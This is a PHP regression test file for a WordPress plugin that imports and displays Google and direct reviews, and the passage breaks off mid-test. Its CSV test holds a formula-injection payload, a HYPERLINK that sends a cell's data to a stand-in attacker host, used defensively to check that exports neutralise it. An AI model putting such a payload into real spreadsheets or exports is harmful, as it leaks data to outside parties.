<?php
/**
 * Regression tests, run inside WordPress by tests/run.sh with
 * `wp eval-file tests/cases.php --user=admin`. The phase comes from the
 * IFR_PHASE environment variable; some phases need wp-config.php changes
 * that run.sh makes between them.
 *
 * Prints PASS / FAIL lines and exits non-zero if anything failed.
 */

$GLOBALS['ifr_failures'] = 0;

function ifr_check( $condition, $label ) {
	if ( ! $condition ) {
		$GLOBALS['ifr_failures']++;
	}
	echo ( $condition ? 'PASS ' : 'FAIL ' ) . $label . "\n";
}

function ifr_raw() {
	return get_option( 'wholefeed_google' );
}

function ifr_review( $name, $rating, $text, $date, $source = 'google' ) {
	return wp_insert_post(
		wp_slash(
			array(
				'post_type'   => 'wholefeed_review',
				'post_status' => 'publish',
				'post_title'  => $name,
				'meta_input'  => array(
					'_wholefeed_reviewer_name'      => $name,
					'_wholefeed_rating'             => $rating,
					'_wholefeed_review_text'        => $text,
					'_wholefeed_review_date'        => $date,
					'_wholefeed_source'             => $source,
					'_wholefeed_display_on_website' => '1',
				),
			)
		)
	);
}

function ifr_page() {
	ob_start();
	wholefeed_google_render_page();
	return ob_get_clean();
}

function ifr_connection( $extra = array() ) {
	wholefeed_google_update(
		array_merge(
			array(
				'client_id'      => 'cid.apps.googleusercontent.com',
				'client_secret'  => 'GOCSPX-test-secret',
				'refresh_token'  => 'rt-1',
				'account'        => 'accounts/111',
				'location'       => 'locations/222',
				'location_title' => 'Test Co Melbourne',
				'key_changed'    => 0,
			),
			$extra
		)
	);
}

$phase = getenv( 'IFR_PHASE' );
echo "== phase: $phase" . ( function_exists( 'wholefeed_crypto_key_source' ) ? ' (key source: ' . wholefeed_crypto_key_source() . ')' : ' (plugin inactive)' ) . "\n";

switch ( $phase ) {

	case 'main':
		/* Permissions: Editors and Administrators only. */
		$users = array();
		foreach ( array( 'editor', 'author', 'contributor' ) as $role ) {
			$users[ $role ] = wp_insert_user( array( 'user_login' => "t_$role", 'user_pass' => wp_generate_password(), 'role' => $role, 'user_email' => "$role@example.test" ) );
		}
		$cap = get_post_type_object( 'wholefeed_review' )->cap;
		$any = ifr_review( 'Perm Test', 5, '', '2026-01-01' );
		ifr_check( user_can( $users['editor'], $cap->create_posts ) && user_can( $users['editor'], 'edit_post', $any ), 'editor can add and edit reviews' );
		ifr_check( ! user_can( $users['author'], $cap->create_posts ) && ! user_can( $users['author'], 'edit_post', $any ), 'author cannot add or edit reviews' );
		ifr_check( ! user_can( $users['contributor'], $cap->create_posts ), 'contributor cannot add reviews' );
		wp_delete_post( $any, true );

		/* CSV: a quote after a backslash cannot break out of its cell. */
		$evil = '\\",=HYPERLINK("https://evil.example/?x="&A2,"x"),"';
		$fh   = fopen( 'php://temp', 'w+' );
		fputcsv( $fh, array( 'a', wholefeed_csv_cell( $evil ), 'c' ), ',', '"', '' );
		rewind( $fh );
		$fields = str_getcsv( trim( stream_get_contents( $fh ) ), ',', '"', '' );
		ifr_check( 3 === count( $fields ) && $fields[1] === $evil, 'CSV cell with \\" stays one cell' );
		ifr_check( "' =1+1" === wholefeed_csv_cell( ' =1+1' ), 'CSV formula after leading space is neutralised' );

		/* Backslashes survive saving. */
		$bs = ifr_review( 'Back\\Slash', 4, 'C:\\path', '2026-01-02', 'direct' );
		ifr_check( 'Back\\Slash' === get_post_meta( $bs, '_wholefeed_reviewer_name', true ) && 'C:\\path' === get_post_meta( $bs, '_wholefeed_review_text', true ), 'backslashes kept' );
		wp_delete_post( $bs, true );

		/* Admin notices are plain text. */
		wholefeed_google_notice( 'error', '<a href="x">link</a>' );
		ob_start();
		wholefeed_google_print_notice();
		ifr_check( false === strpos( ob_get_clean(), '<a href="x">' ), 'notices are escaped' );

		/* Encryption at rest and migration of plain values. */
		update_option( 'wholefeed_google', array( 'client_id' => 'cid.apps.googleusercontent.com', 'client_secret' => 'GOCSPX-plain', 'refresh_token' => 'rt-1', 'access_token' => '', 'account' => 'accounts/111', 'location' => 'locations/222', 'location_title' => 'Test Co Melbourne' ), false );
		wholefeed_google_migrate_encryption();
		$raw = ifr_raw();
		foreach ( wholefeed_google_private_keys() as $k ) {
			if ( '' !== $raw[ $k ] && ! wholefeed_is_encrypted( $raw[ $k ] ) ) {
				ifr_check( false, "private field $k encrypted" );
			}
		}
		ifr_check( false === strpos( serialize( $raw ), 'GOCSPX-plain' ) && false === strpos( serialize( $raw ), 'accounts/111' ), 'no plain secrets or IDs in the database' );
		ifr_check( 'Test Co Melbourne' === $raw['location_title'], 'public location name left readable' );
		ifr_check( 'GOCSPX-plain' === wholefeed_google_get()['client_secret'], 'values decrypt' );
		ifr_check( wholefeed_encrypt( 'x' ) !== wholefeed_encrypt( 'x' ), 'fresh nonce each time' );
		ifr_check( false === wholefeed_decrypt( 'ifr1:' . base64_encode( str_repeat( 'a', 60 ) ) ), 'tampered value rejected' );

		/* Client Secret is never sent back to the page. */
		wholefeed_google_update( array( 'refresh_token' => '', 'location' => '', 'account' => '' ) );
		$page = ifr_page();
		ifr_check( false === strpos( $page, 'GOCSPX-plain' ) && false !== strpos( $page, 'Saved. Leave blank to keep it.' ), 'secret not in page' );
		ifr_check( false !== strpos( $page, 'value="Connect to Google"' ), 'connect offered when keys are in wp-config.php' );

		/* Reconnect button when Google stops accepting the connection. */
		ifr_connection( array( 'needs_reconnect' => 1 ) );
		ifr_check( false !== strpos( ifr_page(), 'value="Reconnect"' ), 'Reconnect button shown' );
		wholefeed_google_update( array( 'needs_reconnect' => 0 ) );

		/* API paths and query values. */
		$bad = wholefeed_google_api_get( 'https://mybusiness.googleapis.com/v4/accounts/111/../x' );
		ifr_check( is_wp_error( $bad ) && 'wholefeed_google_bad_url' === $bad->get_error_code(), 'odd API path refused' );
		delete_option( 'ifr_mock_log' );
		wholefeed_google_list_locations();
		ifr_check( (bool) preg_grep( '#readMask=name%2Ctitle%2CstorefrontAddress#', (array) get_option( 'ifr_mock_log' ) ), 'query values encoded' );

		/* Matching: far-dated rating-only candidate, any review linkable by hand. */
		$li    = ifr_review( 'Li Wei', 5, '', '2025-01-20' );
		$aisha = ifr_review( 'Aisha Khan', 5, '', '' );
		update_option( 'ifr_mock_fixture', 1 );
		$reviews = wholefeed_google_fetch_reviews();
		ifr_check( is_array( $reviews ) && 6 === count( $reviews ), 'reviews fetched' );
		$plan = wholefeed_google_build_plan( $reviews );
		ifr_check( isset( $plan['matches']['g-ratingonly'][0] ) && $li === $plan['matches']['g-ratingonly'][0]['post_id'], 'rating-only review offered as a match despite the date gap' );
		set_transient( 'wholefeed_google_plan_' . get_current_user_id(), $plan, 600 );
		ob_start();
		wholefeed_google_render_preview();
		$preview = ob_get_clean();
		ifr_check( false !== strpos( $preview, '#' . $aisha . '"' ) && 1 === substr_count( $preview, '<datalist' ), 'any unlinked review offered for linking, from one shared list' );
		$result = wholefeed_google_apply_plan( $plan, array( 'g-new1' => 'link:' . $aisha, 'g-new2' => 'bogus' ) );
		wholefeed_google_record_result( $result );
		ifr_check( 'g-new1' === get_post_meta( $aisha, '_wholefeed_google_review_id', true ), 'manual link applied' );
		ifr_check( 6 === $result['imported'] + $result['linked'] && 0 === $result['hidden'], 'unknown decision falls back to the default (' . wp_json_encode( $result ) . ')' );

		/* Later sync: edit, removal, new review. */
		update_option( 'ifr_mock_fixture', 2 );
		$stale  = wholefeed_google_build_plan( wholefeed_google_fetch_reviews() ); // A preview made before the sync below.
		$result = wholefeed_google_run_sync();
		ifr_check( ! is_wp_error( $result ) && 1 === $result['updated'] && 1 === $result['imported'] && 1 === $result['missing'], 'second sync updates, imports and flags (' . wp_json_encode( $result ) . ')' );

		/* 2.9.3: an out-of-date preview applied after a sync adds no copies. */
		$again  = wholefeed_google_apply_plan( $stale, array() );
		$copies = get_posts( array( 'post_type' => 'wholefeed_review', 'post_status' => 'any', 'fields' => 'ids', 'posts_per_page' => -1, 'meta_key' => '_wholefeed_google_review_id', 'meta_value' => 'g-new3' ) );
		ifr_check( 0 === $again['imported'] && 1 === count( $copies ), 'stale preview imports nothing twice (' . wp_json_encode( $again ) . ', ' . count( $copies ) . ' copies)' );

		/* 2.9.3: one sync at a time, across requests. */
		ifr_check( wholefeed_google_lock() && ! wholefeed_google_lock(), 'sync lock can only be taken once' );
		$blocked = wholefeed_google_run_sync();
		ifr_check( is_wp_error( $blocked ) && 'wholefeed_google_locked' === $blocked->get_error_code(), 'a sync while another runs is refused' );
		wholefeed_google_unlock();
		ifr_check( wholefeed_google_lock(), 'lock free again once released' );
		$GLOBALS['wpdb']->update( $GLOBALS['wpdb']->options, array( 'option_value' => (string) ( time() - HOUR_IN_SECONDS ) ), array( 'option_name' => 'wholefeed_google_sync_lock' ) );
		ifr_check( wholefeed_google_lock(), 'a lock left by a sync that died is taken over' );
		wholefeed_google_unlock();
		ifr_check( ! is_wp_error( wholefeed_google_run_sync() ), 'sync runs, and releases the lock, after all that' );
		ifr_check( wholefeed_google_lock(), 'lock released after a sync' );
		wholefeed_google_unlock();

		/* 2.9.3: failed imports are counted and reported. */
		add_filter( 'wp_insert_post_empty_content', '__return_true' );
		$failed = wholefeed_google_apply_plan( array( 'reviews' => array( array( 'id' => 'g-fails', 'name' => 'Nora', 'rating' => 5, 'text' => 'x', 'date' => '2026-01-01', 'updated' => '', 'default' => 'import' ) ), 'existing' => array(), 'matches' => array() ) );
		remove_filter( 'wp_insert_post_empty_content', '__return_true' );
		ifr_check( 1 === $failed['failed'] && 0 === $failed['imported'] && false !== strpos( wholefeed_google_describe_result( $failed ), '1 review could not be saved' ), 'failed import counted and reported' );
		ifr_check( wholefeed_is_encrypted( ifr_raw()['access_token'] ), 'refreshed access token stored encrypted' );

		/* Review cache. */
		delete_transient( 'wholefeed_review_cache' );
		$first = wholefeed_get_reviews();
		ifr_check( false !== get_transient( 'wholefeed_review_cache' ), 'reviews cached after loading' );
		update_post_meta( $li, '_wholefeed_rating', 3 );
		ifr_check( false === get_transient( 'wholefeed_review_cache' ), 'cache cleared when a review changes' );
		$again = wp_list_pluck( wholefeed_get_reviews(), 'rating', 'id' );
		ifr_check( 3 === (int) $again[ $li ], 'reloaded reviews show the change' );
		$new = ifr_review( 'Cache New', 5, 'New one', '2026-02-02', 'direct' );
		ifr_check( count( wholefeed_get_reviews() ) === count( $first ) + 1, 'new review appears' );
		wp_trash_post( $new );
		ifr_check( count( wholefeed_get_reviews() ) === count( $first ), 'trashed review disappears' );

		/* Cold cache build: a fixed number of queries, not one per review. */
		for ( $n = 0; $n < 60; $n++ ) {
			$q = ifr_review( "Bulk $n", 4, "Bulk review $n", '2025-05-05', 'direct' );
			wp_set_object_terms( $q, 'bulk', 'wholefeed_review_category' );
		}
		wholefeed_delete_review_caches();
		global $wpdb;
		$before = $wpdb->num_queries;
		wholefeed_get_reviews();
		$queries = $wpdb->num_queries - $before;
		ifr_check( $queries < 20, "cold cache build uses few queries ($queries for " . count( wholefeed_get_reviews() ) . ' reviews)' );
		$cached = get_transient( 'wholefeed_review_cache' );
		ifr_check( ! isset( $cached['reviews'][0]['source']['icon'] ), 'cache stores no icons' );

		/* Same-request memo: a second widget does not read the cache again. */
		$before = $wpdb->num_queries;
		wholefeed_get_reviews();
		ifr_check( $wpdb->num_queries === $before, 'second load in a request costs no queries' );

		/* Stale cache: changes after someone else rebuilt the cache are flushed at shutdown. */
		wholefeed_flush_review_cache();
		wholefeed_get_reviews(); // Rebuilt mid-"import".
		update_post_meta( $q, '_wholefeed_rating', 2 );
		set_transient( 'wholefeed_review_cache', array( 'key' => wholefeed_cache_key(), 'reviews' => array() ), 600 ); // Another request's stale rebuild.
		do_action( 'shutdown' );
		ifr_check( false === get_transient( 'wholefeed_review_cache' ), 'cache flushed again at the end of a request that changed reviews' );

		/* Batches: only the first batch is in the page. */
		$html  = do_shortcode( '[wholefeed_reviews limit="0"]' );
		$cards = substr_count( $html, '<article class="if-review-card' );
		ifr_check( wholefeed_batch_size() === $cards, "limit 0 renders one batch ($cards cards)" );
		ifr_check( false !== strpos( $html, 'data-more-url=' ) && false !== strpos( $html, 'class="if-show-more"' ), 'Show more set up to fetch the rest' );
		$html = do_shortcode( '[wholefeed_reviews limit="6"]' );
		ifr_check( 6 === substr_count( $html, '<article class="if-review-card' ) && false === strpos( $html, ' hidden>' ), 'limit 6 renders six cards, none hidden' );
		$html = do_shortcode( '[wholefeed_reviews limit="6" show_more="no"]' );
		ifr_check( false === strpos( $html, 'data-more-url=' ), 'no Show more when turned off' );
		$html = do_shortcode( '[wholefeed_reviews layout="carousel" limit="0"]' );
		ifr_check( wholefeed_batch_size() === substr_count( $html, '<article class="if-review-card' ) && false !== strpos( $html, 'data-more-url=' ), 'carousel without a limit loads in batches' );

		/* REST batches: complete, no repeats, hidden reviews never returned. */
		$total = count( array_filter( wholefeed_get_reviews(), function ( $r ) { return $r['display']; } ) );
		foreach ( array( 'newest', 'random' ) as $order ) {
			$seen_ids = array();
			$offset   = 0;
			$more     = true;
			$guard    = 0;
			while ( $more && $guard++ < 20 ) {
				$request = new WP_REST_Request( 'GET', '/wholefeed/v1/cards' );
				$request->set_query_params( array( 'order' => $order, 'seed' => 12345, 'offset' => $offset, 'count' => 10 ) );
				$data = rest_do_request( $request )->get_data();
				preg_match_all( '/aria-label="Review by ([^"]+)"/', $data['html'], $m );
				$seen_ids = array_merge( $seen_ids, $m[1] );
				$offset   = $data['offset'];
				$more     = $data['more'];
			}
			$expected = wp_list_pluck( wholefeed_display_list( wholefeed_get_reviews(), $order, 12345, wholefeed_get_options(), 3 ), 'name' );
			$got      = array_map( 'html_entity_decode', $seen_ids );
			sort( $expected );
			sort( $got );
			ifr_check( $got === $expected, "REST batches return every shown review exactly once ($order: " . count( $seen_ids ) . " of $total)" );
		}
		$request = new WP_REST_Request( 'GET', '/wholefeed/v1/cards' );
		$request->set_query_params( array( 'count' => 100 ) );
		$all_html = rest_do_request( $request )->get_data()['html'];
		ifr_check( false === strpos( $all_html, 'Hidden Harriet' ) || ! get_post( $hidden ), 'REST never returns hidden reviews' );

		/* Rating badge from cached totals, as one sentence. */
		delete_transient( 'wholefeed_stats_cache' );
		$badge = do_shortcode( '[wholefeed_rating]' );
		ifr_check( false !== get_transient( 'wholefeed_stats_cache' ), 'badge totals cached' );
		ifr_check( (bool) preg_match( '/<span class="if-rating-value">[\d.]+<\/span> from [\d,]+ reviews/', $badge ), 'badge reads as one sentence' );
		$stats = wholefeed_get_stats( array(), array( 'bulk' ) );
		ifr_check( 60 === $stats['count'], 'stats for a category' );

		/* Preview choices arrive as one JSON field. */
		$parsed = wholefeed_google_parse_decisions( array( 'decisions' => wp_slash( wp_json_encode( array( 'g-1' => 'skip', 'g-2' => 'link:12', 'g-3' => array( 'x' ) ) ) ) ) );
		ifr_check( array( 'g-1' => 'skip', 'g-2' => 'link:12' ) === $parsed, 'decisions JSON parsed, non-text values dropped' );

		/* Location list stored encrypted. */
		wholefeed_google_store_locations( array( array( 'account' => 'accounts/999', 'location' => 'locations/888', 'title' => 'Branch' ) ) );
		$raw_loc = get_transient( 'wholefeed_google_locations_' . get_current_user_id() );
		ifr_check( is_string( $raw_loc ) && false === strpos( $raw_loc, 'accounts/999' ), 'location list encrypted at rest' );
		$loaded = wholefeed_google_load_locations();
		ifr_check( isset( $loaded[0]['location'] ) && 'locations/888' === $loaded[0]['location'], 'location list reads back' );

		/* Settings stored once so later views need no extra query. */
		delete_option( 'wholefeed_options' );
		wholefeed_get_options();
		ifr_check( is_array( get_option( 'wholefeed_options' ) ), 'default settings stored on first use' );

		/* Multibyte helpers. */
		ifr_check( 'ÉLAN' === wholefeed_strtoupper( 'élan' ) && 'élan' === wholefeed_strtolower( 'ÉLAN' ), 'multibyte case helpers' );

		/* Appearance options (2.6.0). */
		$clean = wholefeed_sanitize_options( array( 'color_scheme' => 'neon', 'card_style' => 'outlined', 'density' => 'compact', 'text_size' => 'huge', 'star_color' => 'not-a-colour', 'hover_lift' => '1' ) );
		ifr_check( 'theme' === $clean['color_scheme'] && 'outlined' === $clean['card_style'] && 'compact' === $clean['density'] && 'default' === $clean['text_size'] && '' === $clean['star_color'] && 1 === $clean['hover_lift'], 'appearance options sanitised (bad values fall back to defaults)' );
		$opts = array_merge( wholefeed_get_options(), array( 'color_scheme' => 'dark', 'card_style' => 'shadow', 'density' => 'comfortable', 'text_size' => 'large', 'hover_lift' => 0 ) );
		ifr_check( array( 'if-scheme-dark', 'if-text-large' ) === wholefeed_style_classes( $opts ), 'classes only for non-default choices' );
		ifr_check( array( 'if-scheme-light', 'if-card-minimal', 'if-text-large' ) === wholefeed_style_classes( $opts, array( 'color_scheme' => 'light', 'card_style' => 'minimal', 'density' => 'bogus' ) ) || array( 'if-card-minimal', 'if-text-large' ) === wholefeed_style_classes( $opts, array( 'color_scheme' => 'light', 'card_style' => 'minimal', 'density' => 'bogus' ) ), 'per-widget overrides win; unknown values ignored' );
		$html = do_shortcode( '[wholefeed_reviews limit="2" scheme="dark" card_style="outlined" density="spacious"]' );
		ifr_check( false !== strpos( $html, 'if-scheme-dark' ) && false !== strpos( $html, 'if-card-outlined' ) && false !== strpos( $html, 'if-density-spacious' ), 'shortcode style attributes become classes' );
		$block = wholefeed_render_block( array( 'limit' => 2, 'scheme' => 'auto', 'cardStyle' => 'flat' ) );
		ifr_check( false !== strpos( $block, 'if-scheme-auto' ) && false !== strpos( $block, 'if-card-flat' ), 'block style options become classes' );
		$saved = get_option( 'wholefeed_options' );
		update_option( 'wholefeed_options', array_merge( $saved, array( 'star_color' => '#ffbf00' ) ) );
		ifr_check( false !== strpos( wholefeed_build_dynamic_css(), '--if-star-color:#ffbf00' ), 'star colour in the generated CSS' );
		ifr_check( 21.0 === round( wholefeed_contrast_ratio( '#000000', '#ffffff' ), 1 ) && 1.0 === round( wholefeed_contrast_ratio( '#777', '#777777' ), 1 ), 'contrast ratio' );

		/* "View on" links name the reviewer for screen readers (2.7.1). */
		$sample = array_values( wholefeed_get_reviews() )[0];
		$sample = array_merge( $sample, array( 'name' => 'Suzy H', 'url' => 'https://example.com/r/1' ) );
		$card_opts = array_merge( wholefeed_get_options(), array( 'show_review_links' => 1 ) );
		ob_start();
		wholefeed_render_card( $sample, $card_opts );
		$card = ob_get_clean();
		ifr_check( (bool) preg_match( '/>\s*View [^<]+<span class="if-sr-only">, review by Suzy H<\/span>/', $card ), 'review link names the reviewer after the visible words' );
		ob_start();
		wholefeed_render_card( array_merge( $sample, array( 'name' => '' ) ), $card_opts );
		$card = ob_get_clean();
		ifr_check( false !== strpos( $card, 'example.com/r/1' ) && false === strpos( $card, 'review by' ), 'no reviewer suffix when the name is empty' );
		ifr_check( false !== strpos( file_get_contents( WHOLEFEED_PATH . 'assets/css/reviews.css' ), 'currentColor 90%, transparent' ), 'theme scheme meta text at 90% strength' );

		/* 3.0.0: no hiding by rating; hiding needs a reason; visitors are told. */
		$mod_a = ifr_review( 'Mod Spam', 1, 'Buy cheap pills', '2026-04-01', 'direct' );
		$mod_b = ifr_review( 'Mod Dup', 2, 'Same again', '2026-04-02', 'direct' );
		$mod_c = ifr_review( 'Mod Fine', 1, 'Slow to reply.', '2026-04-03', 'direct' );
		foreach ( array( $mod_a, $mod_b, $mod_c ) as $mod_id ) {
			wp_set_object_terms( $mod_id, 'moderation-test', 'wholefeed_review_category' );
		}
		ifr_check( ! wholefeed_set_visibility( $mod_c, 'low-rating' ) && '' === wholefeed_hidden_reason( $mod_c ), 'hiding without an allowed reason is refused' );
		ifr_check( ! wholefeed_set_visibility( $mod_c, WHOLEFEED_REASON_NEEDED ), '"reason needed" cannot be chosen' );
		wholefeed_set_visibility( $mod_a, 'spam' );
		wholefeed_set_visibility( $mod_b, 'duplicate' );
		ifr_check( 'spam' === wholefeed_hidden_reason( $mod_a ) && '0' === get_post_meta( $mod_a, '_wholefeed_display_on_website', true ), 'hidden with a reason' );
		$mod_html = do_shortcode( '[wholefeed_reviews category="moderation-test"]' );
		preg_match( '#<p class="if-reviews-withheld">\s*(.*?)\s*</p>#s', $mod_html, $mod_note );
		ifr_check( isset( $mod_note[1] ) && '2 reviews are not shown: 1 spam or fake and 1 duplicate. The rating and review count include them.' === $mod_note[1], 'visitors told how many are hidden and why (' . ( isset( $mod_note[1] ) ? $mod_note[1] : 'no note' ) . ')' );
		ifr_check( false !== strpos( $mod_html, 'Mod Fine' ) && false === strpos( $mod_html, 'Buy cheap pills' ), 'the 1-star review without a reason stays shown' );
		ifr_check( (bool) preg_match( '/if-reviews-score">1\.3</', $mod_html ), 'hidden reviews still count in the average' );
		ifr_check( false === strpos( do_shortcode( '[wholefeed_reviews category="mortgages"]' ), 'not shown' ), 'no notice when nothing is hidden' );
		wholefeed_set_visibility( $mod_b, '' );
		ifr_check( '' === wholefeed_hidden_reason( $mod_b ) && '' === get_post_meta( $mod_b, '_wholefeed_hidden_reason', true ), 'showing again clears the reason' );
		update_post_meta( $mod_c, '_wholefeed_display_on_website', '0' ); // As an earlier version left it.
		ifr_check( 1 === wholefeed_mark_reasonless_hidden() && WHOLEFEED_REASON_NEEDED === wholefeed_hidden_reason( $mod_c ), 'reviews hidden before 3.0.0 marked "reason needed"' );
		ifr_check( false !== strpos( do_shortcode( '[wholefeed_reviews category="moderation-test"]' ), '1 awaiting a moderation reason' ), 'and visitors are told about them too' );
		wholefeed_set_visibility( $mod_c, '' );
		preg_match( '#<p class="if-reviews-withheld">\s*(.*?)\s*</p>#s', do_shortcode( '[wholefeed_reviews category="moderation-test"]' ), $one_note );
		ifr_check( isset( $one_note[1] ) && '1 review is not shown: spam or fake. The rating and review count include it.' === $one_note[1], 'one hidden review reads naturally (' . ( isset( $one_note[1] ) ? $one_note[1] : 'no note' ) . ')' );
		ifr_check( ! isset( wholefeed_sanitize_options( array( 'min_rating' => 4 ) )['min_rating'] ) && ! isset( wholefeed_default_options()['min_rating'] ), 'the low-rating filter setting is gone' );
		$opts_before = get_option( 'wholefeed_options' );
		update_option( 'wholefeed_options', array_merge( $opts_before, array( 'min_rating' => 4 ) ) );
		update_option( 'wholefeed_version', '2.9.3' );
		wholefeed_upgrade();
		ifr_check( ! isset( get_option( 'wholefeed_options' )['min_rating'] ) && 4 === (int) get_option( 'wholefeed_rating_filter_removed' ), 'updating removes a saved filter and remembers to say so' );
		delete_option( 'wholefeed_rating_filter_removed' );
		update_option( 'wholefeed_version', WHOLEFEED_VERSION );
		ifr_check( false !== strpos( do_shortcode( '[wholefeed_reviews order="highest" limit="2" show_more="no"]' ), 'data-more-url=' ), 'highest-first always lets visitors load the rest' );
		$locked = wholefeed_sanitize_options( array( 'order' => 'highest', 'limit' => 5 ) );
		ifr_check( 1 === $locked['show_more'] && 0 === wholefeed_sanitize_options( array( 'order' => 'newest', 'limit' => 5 ) )['show_more'], 'saving "Highest rating first" keeps Show more on; other orders can turn it off' );
		wholefeed_register_settings();
		ob_start();
		do_settings_sections( 'wholefeed-settings' );
		$lock_html = ob_get_clean();
		unregister_setting( 'wholefeed_settings_group', WHOLEFEED_OPTION_KEY );
		ifr_check( (bool) preg_match( '#<p class="description if-reviews-field-note" id="if-reviews-show-more-note" hidden>[^<]*Featured Review blocks#', $lock_html ), 'settings explain the lock and point to Featured Review blocks' );
		ifr_check( false === strpos( do_shortcode( '[wholefeed_reviews order="newest" limit="2" show_more="no"]' ), 'data-more-url=' ), 'other orders can still stop at the limit' );
		$csv_fh = fopen( 'php://memory', 'w+' );
		fwrite( $csv_fh, "reviewer_name,rating,review_text,display,hidden_reason\nCsv Hidden,1,Spam text,no,Spam or fake\nCsv NoReason,1,Bad service,no,\n" );
		rewind( $csv_fh );
		$csv = wholefeed_import_csv_stream( $csv_fh, false );
		fclose( $csv_fh );
		$csv_ids = get_posts( array( 'post_type' => 'wholefeed_review', 'post_status' => 'any', 'fields' => 'ids', 'posts_per_page' => -1, 'title' => 'Csv Hidden' ) );
		$csv_ok  = get_posts( array( 'post_type' => 'wholefeed_review', 'post_status' => 'any', 'fields' => 'ids', 'posts_per_page' => -1, 'title' => 'Csv NoReason' ) );
		ifr_check( 2 === $csv['imported'] && 'spam' === wholefeed_hidden_reason( $csv_ids[0] ) && '' === wholefeed_hidden_reason( $csv_ok[0] ) && 1 === $csv['error_count'], 'CSV: hidden only with a reason; without one, imported as shown and reported (' . wp_json_encode( $csv ) . ')' );
		$gplan = array(
			'reviews'  => array(
				array( 'id' => 'g-mod1', 'name' => 'G Spam', 'rating' => 1, 'text' => 'spam', 'date' => '2026-01-01', 'updated' => '', 'default' => 'import' ),
				array( 'id' => 'g-mod2', 'name' => 'G Low', 'rating' => 1, 'text' => 'bad', 'date' => '2026-01-01', 'updated' => '', 'default' => 'import' ),
			),
			'existing' => array(),
			'matches'  => array(),
		);
		$gres = wholefeed_google_apply_plan( $gplan, array( 'g-mod1' => 'hide:spam', 'g-mod2' => 'hide:' . WHOLEFEED_REASON_NEEDED ) );
		$gmap = wholefeed_google_linked_ids();
		ifr_check( 2 === $gres['imported'] && 1 === $gres['hidden'] && 'spam' === wholefeed_hidden_reason( $gmap['g-mod1'] ) && '' === wholefeed_hidden_reason( $gmap['g-mod2'] ), 'Google: every review imported; hidden only with an allowed reason (' . wp_json_encode( $gres ) . ')' );
		wholefeed_google_update( array( 'skipped' => array( 'g-old-skip' ) ) );
		$old_skip = wholefeed_google_build_plan( array( array( 'id' => 'g-old-skip', 'name' => 'Old Skip', 'rating' => 2, 'text' => 'meh', 'date' => '2025-01-01', 'updated' => '' ) ) );
		ifr_check( 'hide:' . WHOLEFEED_REASON_NEEDED === $old_skip['reviews'][0]['default'], 'reviews skipped by earlier versions are imported hidden, reason needed' );
		set_transient( 'wholefeed_google_plan_' . get_current_user_id(), $old_skip, 600 );
		ob_start();
		wholefeed_google_render_preview();
		$gprev = ob_get_clean();
		ifr_check( false === strpos( $gprev, 'value="skip"' ) && false !== strpos( $gprev, 'value="hide:spam"' ), 'preview offers moderation reasons, not Skip' );
		delete_transient( 'wholefeed_google_plan_' . get_current_user_id() );
		wholefeed_google_update( array( 'skipped' => array() ) );

		/* 4.0.0: a limit with no way to reach the rest says so; fresh sites get no earlier names. */
		$lim = do_shortcode( '[wholefeed_reviews limit="2" show_more="no" order="newest"]' );
		preg_match( '#if-reviews-limit">\s*(.*?)\s*</p>#s', $lim, $lim_note );
		$lim_total = count( wholefeed_display_list( wholefeed_get_reviews(), 'newest', 0, wholefeed_get_options(), 3 ) );
		ifr_check( isset( $lim_note[1] ) && "Showing 2 of $lim_total reviews." === $lim_note[1], 'limit without Show more says what is left out (' . ( isset( $lim_note[1] ) ? $lim_note[1] : 'no note' ) . ')' );
		ifr_check( false !== strpos( do_shortcode( '[wholefeed_reviews layout="carousel" limit="2"]' ), 'if-reviews-limit' ), 'so does a carousel that stops at its limit' );
		ifr_check( false === strpos( do_shortcode( '[wholefeed_reviews limit="2"]' ) . do_shortcode( '[wholefeed_reviews limit="2" show_more="no" order="highest"]' ) . do_shortcode( '[wholefeed_reviews limit="500" show_more="no"]' ) . do_shortcode( '[wholefeed_reviews paginate="2"]' ), 'if-reviews-limit' ), 'no line when every review can be reached' );
		ifr_check( 'no' === get_option( 'wholefeed_legacy' ) && ! shortcode_exists( 'if_reviews' ) && ! WP_Block_Type_Registry::get_instance()->is_registered( 'if-reviews/reviews' ) && false !== strpos( wholefeed_google_redirect_uri(), 'action=wholefeed_google_callback' ), 'a new site registers none of the earlier names' );
		ifr_check( false === strpos( ifr_page(), '<script' ) && false === strpos( $gprev, '<script' ), 'no inline script tags on the Google screens' );

		/* Modern Web Guidance fixes (2.9.1). */
		$long = array_merge( $sample, array( 'name' => 'Suzy H', 'text' => str_repeat( 'Lovely service and clear advice throughout. ', 12 ) ) );
		ob_start();
		wholefeed_render_card( $long, array_merge( $card_opts, array( 'excerpt_length' => 80 ) ) );
		$card = ob_get_clean();
		ifr_check( false !== strpos( $card, '<span class="if-read-more-label">Read more</span><span class="if-sr-only">, review by Suzy H</span>' ), '"Read more" names the reviewer for screen readers' );
		$html = do_shortcode( '[wholefeed_reviews layout="carousel" autoplay="5" limit="0"]' ) . do_shortcode( '[wholefeed_reviews limit="2"]' );
		ifr_check( false === strpos( $html, 'aria-pressed' ), 'pause button has no aria-pressed (its label changes instead)' );
		ifr_check( false !== strpos( do_shortcode( '[wholefeed_reviews limit="1"]' ), 'data-loaded-one="%d more review loaded" data-loaded="%d more reviews loaded"' ), '"Show more" carries the loaded announcement' );
		wholefeed_register_settings(); // admin_init doesn't run under WP-CLI.
		ob_start();
		do_settings_sections( 'wholefeed-settings' );
		$fields = ob_get_clean();
		unregister_setting( 'wholefeed_settings_group', WHOLEFEED_OPTION_KEY ); // Its save filter would change later tests.
		ifr_check( false !== strpos( $fields, '<label for="if-reviews-color-scheme">' ) && false !== strpos( $fields, '<label for="if-reviews-star-color">' ), 'settings titles are labels for their inputs' );
		ifr_check( false !== strpos( $fields, 'aria-describedby="if-reviews-theme-dark-selector-description"' ) && false !== strpos( $fields, 'id="if-reviews-theme-dark-selector-description"' ) && false !== strpos( $fields, 'spellcheck="false"' ), 'help text linked to its field; selector field without spellcheck' );
		$css = file_get_contents( WHOLEFEED_PATH . 'assets/css/reviews.css' );
		ifr_check( false === strpos( $css, 'px * var(--if-text-scale' ) && false !== strpos( $css, '--if-px: max(1px, 0.0625rem);' ), 'font sizes follow a larger browser default' );

		/* Editable dark card colours (2.8.0). */
		$clean = wholefeed_sanitize_options( array( 'dark_card_bg_color' => '#102030', 'dark_text_color' => 'nope' ) );
		ifr_check( '#102030' === $clean['dark_card_bg_color'] && '#e8e8e8' === $clean['dark_text_color'], 'dark colours sanitised (bad values fall back to defaults)' );
		$saved = get_option( 'wholefeed_options' );
